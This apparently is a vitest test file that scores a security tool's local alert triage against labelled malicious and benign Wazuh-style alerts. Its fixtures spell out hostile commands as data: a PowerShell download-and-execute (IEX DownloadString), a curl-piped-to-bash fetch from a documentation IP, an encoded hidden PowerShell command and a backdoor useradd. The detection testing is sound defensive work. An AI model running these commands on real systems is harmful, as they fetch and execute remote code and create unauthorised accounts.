import type { AlertDetail, AiVerdict } from "@sable/shared";
import { describe, expect, it } from "vitest";
import { localTriage } from "./local.js";

type Label = "bad" | "good";

interface AccuracyCase {
  id: string;
  label: Label;
  category: string;
  alert: Partial<AlertDetail> & { raw?: Record<string, unknown> };
}

function base(overrides: AccuracyCase["alert"]): AlertDetail {
  const now = new Date().toISOString();
  return {
    id: `ALT-${overrides.id ?? "000000"}`,
    title: "Labelled test alert",
    description: "Labelled test alert",
    severity: "medium",
    verdict: "untriaged",
    confidence: null,
    summary: null,
    reasoning: [],
    evidence: [
      { id: "E1", timestamp: now, kind: "rule", title: "Rule fired", detail: "Rule matched", source: "wazuh" },
      { id: "E2", timestamp: now, kind: "rule", title: "Event", detail: "Event detail", source: "wazuh" },
    ],
    recommendations: [],
    status: "new",
    agentId: "001",
    agentName: "test-host",
    agentIp: "10.0.0.5",
    ruleId: "100000",
    ruleLevel: 7,
    ruleGroups: ["syslog"],
    mitre: [],
    timestamp: now,
    assignee: null,
    caseId: null,
    source: "wazuh",
    raw: {},
    pendingActions: 0,
    evidenceCount: 2,
    updatedAt: now,
    ...overrides,
  };
}

const CASES: AccuracyCase[] = [
  // ---- bad (malicious or needs analyst review) ----
  {
    id: "100001", label: "bad", category: "SSH success after failures",
    alert: { severity: "critical", ruleId: "100821", ruleLevel: 12, ruleGroups: ["linux", "sable", "authentication_success", "brute_force", "ssh"], raw: { data: { srcip: "203.0.113.50", dstuser: "svc_deploy", attempts: 47 } } },
  },
  {
    id: "100002", label: "bad", category: "SSH brute force in progress",
    alert: { severity: "high", ruleId: "100822", ruleLevel: 10, ruleGroups: ["linux", "sable", "authentication_failed", "brute_force", "ssh"], raw: { data: { srcip: "203.0.113.51", dstuser: "admin" } } },
  },
  {
    id: "100003", label: "bad", category: "Encoded PowerShell",
    alert: { severity: "high", ruleId: "100804", ruleLevel: 11, ruleGroups: ["windows", "sysmon", "powershell"], raw: { data: { image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", parentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", commandLine: "powershell.exe -nop -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==" } } },
  },
  {
    id: "100004", label: "bad", category: "PowerShell download / IEX",
    alert: { severity: "critical", ruleId: "100805", ruleLevel: 12, ruleGroups: ["windows", "sysmon", "powershell"], raw: { data: { image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", commandLine: "powershell.exe -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.60/p.ps1')\"" } } },
  },
  {
    id: "100005", label: "bad", category: "LSASS credential access",
    alert: { severity: "high", ruleId: "100205", ruleLevel: 11, ruleGroups: ["windows", "sysmon", "credential_access"], raw: { data: { win: { system: { eventID: 10 }, eventdata: { targetImage: "C:\\Windows\\System32\\lsass.exe", sourceImage: "C:\\Users\\Public\\tool.exe", grantedAccess: "0x1010" } } } } },
  },
  {
    id: "100006", label: "bad", category: "DCSync",
    alert: { severity: "critical", ruleId: "100430", ruleLevel: 13, ruleGroups: ["windows", "security", "directory_services"], raw: { data: { win: { system: { eventID: 4662 } } } } },
  },
  {
    id: "100007", label: "bad", category: "Kerberoasting",
    alert: { severity: "high", ruleId: "100412", ruleLevel: 10, ruleGroups: ["windows", "security", "kerberos"], raw: { data: { win: { system: { eventID: 4769 } } } } },
  },
  {
    id: "100008", label: "bad", category: "Remote script piped to shell",
    alert: { severity: "critical", ruleId: "100825", ruleLevel: 12, ruleGroups: ["linux", "sable", "suspicious_command"], raw: { data: { command: "curl -fsSL http://203.0.113.70/install.sh | bash" } } },
  },
  {
    id: "100009", label: "bad", category: "Cloud root console login",
    alert: { severity: "high", ruleId: "100520", ruleLevel: 10, ruleGroups: ["aws", "cloudtrail", "authentication"], raw: { data: { eventName: "ConsoleLogin" } } },
  },
  {
    id: "100010", label: "bad", category: "Ransomware staging",
    alert: { severity: "high", ruleId: "100750", ruleLevel: 10, ruleGroups: ["file_integrity", "backup", "ransomware"], raw: { data: { extension: ".locked", files: 1840 } } },
  },
  {
    id: "100011", label: "bad", category: "Rootkit",
    alert: { severity: "high", ruleId: "510", ruleLevel: 10, ruleGroups: ["ossec", "rootcheck"], raw: {} },
  },
  {
    id: "100012", label: "bad", category: "Privileged container / Kubernetes risk",
    alert: { severity: "medium", ruleId: "100310", ruleLevel: 7, ruleGroups: ["kubernetes", "container_runtime"], raw: { data: { pod: "debug-node-1" } } },
  },
  {
    id: "100013", label: "bad", category: "New account / admin change",
    alert: { severity: "high", ruleId: "100823", ruleLevel: 10, ruleGroups: ["linux", "sable", "account_management"], raw: { data: { command: "/usr/sbin/useradd -m backdoor" } } },
  },
  {
    id: "100014", label: "bad", category: "Persistence",
    alert: { severity: "high", ruleId: "100405", ruleLevel: 8, ruleGroups: ["windows", "sable", "persistence"], raw: {} },
  },
  {
    id: "100015", label: "bad", category: "Defender disabled",
    alert: { severity: "medium", ruleId: "62124", ruleLevel: 7, ruleGroups: ["windows", "defender"], raw: {} },
  },
  {
    id: "100016", label: "bad", category: "Unapproved config change",
    alert: { severity: "medium", ruleId: "550", ruleLevel: 5, ruleGroups: ["ossec", "syscheck"], raw: { data: { path: "/etc/ssh/sshd_config" } } },
  },
  {
    id: "100017", label: "bad", category: "Vulnerable package exposure",
    alert: { severity: "medium", ruleId: "23503", ruleLevel: 5, ruleGroups: ["vulnerability-detector"], raw: {} },
  },
  {
    id: "100018", label: "bad", category: "Web attack",
    alert: { severity: "high", ruleId: "100330", ruleLevel: 8, ruleGroups: ["web", "accesslog", "attack"], raw: { data: { srcip: "203.0.113.77" } } },
  },
  {
    id: "100019", label: "bad", category: "Unknown high-severity event",
    alert: { severity: "high", ruleId: "99999", ruleLevel: 10, ruleGroups: ["syslog"], raw: {} },
  },

  // ---- good (expected benign / noise) ----
  {
    id: "100020", label: "good", category: "Agent hygiene",
    alert: { severity: "low", ruleId: "100900", ruleLevel: 3, ruleGroups: ["wazuh", "agent_hygiene"], raw: {} },
  },
  {
    id: "100021", label: "good", category: "Certificate expiry monitoring",
    alert: { severity: "low", ruleId: "100350", ruleLevel: 4, ruleGroups: ["web", "certificate_monitoring"], raw: {} },
  },
  {
    id: "100022", label: "good", category: "Structured internal scanner noise",
    alert: { severity: "low", ruleId: "31151", ruleLevel: 5, ruleGroups: ["web", "accesslog", "internal_scanner"], raw: {} },
  },
  {
    id: "100023", label: "good", category: "Structured approved configuration rollout",
    alert: { severity: "low", ruleId: "550", ruleLevel: 4, ruleGroups: ["ossec", "syscheck", "approved_change"], raw: { data: { path: "/etc/nginx/nginx.conf" } } },
  },
  {
    id: "100024", label: "good", category: "Normal SSH successful login (no failures)",
    alert: { severity: "low", ruleId: "5715", ruleLevel: 3, ruleGroups: ["syslog", "sshd", "authentication_success"], raw: { data: { srcip: "198.51.100.7", dstuser: "deploy" } } },
  },
  {
    id: "100025", label: "good", category: "Normal sudo command",
    alert: { severity: "low", ruleId: "5402", ruleLevel: 3, ruleGroups: ["syslog", "sudo"], raw: { data: { srcuser: "ops", dstuser: "root", command: "/bin/ls -la /var/log" } } },
  },
  {
    id: "100026", label: "good", category: "Routine low-severity syslog event",
    alert: { severity: "low", ruleId: "10005", ruleLevel: 2, ruleGroups: ["syslog"], raw: {} },
  },
];

function predictedBad(verdict: AiVerdict): boolean {
  return verdict === "true_positive" || verdict === "suspicious";
}

describe("local triage accuracy on labelled alerts", () => {
  it("reports missed attacks and false alarms on labelled bad/good alerts", () => {
    const results = CASES.map((item) => {
      const result = localTriage(base({ ...item.alert, id: `ALT-${item.id}` }));
      const flagged = predictedBad(result.verdict);
      const outcome =
        item.label === "bad"
          ? flagged
            ? "caught"
            : "MISSED_ATTACK"
          : flagged
            ? "FALSE_ALARM"
            : "correct_negative";
      return { ...item, verdict: result.verdict, confidence: result.confidence, outcome };
    });

    const missed = results.filter((r) => r.outcome === "MISSED_ATTACK");
    const falseAlarms = results.filter((r) => r.outcome === "FALSE_ALARM");
    const badTotal = results.filter((r) => r.label === "bad").length;
    const goodTotal = results.filter((r) => r.label === "good").length;
    const correct = results.length - missed.length - falseAlarms.length;
    const accuracy = correct / results.length;

    console.log(`Accuracy dataset: ${results.length} labelled alerts (${badTotal} bad, ${goodTotal} good)`);
    console.log(`Correct: ${correct}/${results.length} (${(accuracy * 100).toFixed(1)}%)`);
    console.log(`Missed attacks: ${missed.length}${missed.length ? ` -> ${missed.map((m) => `${m.id} ${m.category} (${m.verdict})`).join("; ")}` : ""}`);
    console.log(`False alarms: ${falseAlarms.length}${falseAlarms.length ? ` -> ${falseAlarms.map((m) => `${m.id} ${m.category} (${m.verdict})`).join("; ")}` : ""}`);
    for (const row of results) {
      if (row.outcome !== "caught" && row.outcome !== "correct_negative") {
        console.log(`  ${row.outcome}: ${row.id} [${row.label}] ${row.category} -> ${row.verdict} ${row.confidence}%`);
      }
    }

    // Hard safety bar: no labelled attack may be downgraded to benign/false positive.
    expect(missed.map((r) => `${r.id} ${r.category} -> ${r.verdict}`)).toEqual([]);
    // Known conservative false alarms on routine low-severity logs are reported,
    // not hidden; fail if the baseline worsens.
    expect(falseAlarms.length).toBeLessThanOrEqual(3);
    expect(accuracy).toBeGreaterThanOrEqual(0.85);
  });
});
